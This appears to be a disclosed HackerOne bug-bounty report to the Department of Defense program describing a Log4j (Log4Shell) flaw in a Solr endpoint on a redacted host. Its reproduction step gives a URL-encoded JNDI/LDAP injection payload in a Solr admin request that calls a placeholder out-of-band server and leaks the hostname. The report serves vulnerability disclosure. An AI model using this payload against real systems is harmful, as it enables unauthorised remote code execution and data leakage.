---
title: "solr_log4j - http://██████████"
type: raw-vuln-report
source: hackerone
program: deptofdefense
platform_id: "1631370"
url: https://hackerone.com/reports/1631370
severity: critical
state: closed
published: 2022-09-06
submitted: 2022-07-08
fetched_at: 2026-11-04
immutable: true
---

# solr_log4j - http://██████████

## Report Details
- **Report ID**: 1631370
- **URL**: https://hackerone.com/reports/1631370
- **State**: Closed
- **Severity**: critical
- **Submitted**: 2022-07-08T14:08:07.860Z
- **Disclosed**: 2022-09-06T19:10:39.069Z

## Reporter
- **Username**: hachimanxienim
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: deptofdefense

## Vulnerability Information
Hi security team, i found a solr log4j vulnerability in your aplication

## Impact

Logging untrusted or user controlled data with a vulnerable version of Log4J may result in Remote Code Execution (RCE) against your application. This includes untrusted data included in logged errors such as exception traces, authentication failures, and other unexpected vectors of user controlled input

## System Host(s)
████████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
Just send get request to this path and change your interact server

PATH ----> http://████████/solr/admin/collections?action=$%7Bjndi:ldap://$%7BhostName%7D.YOURINTERACTSERVER/a%7D

## Suggested Mitigation/Remediation Actions




## Attachments
No attachments
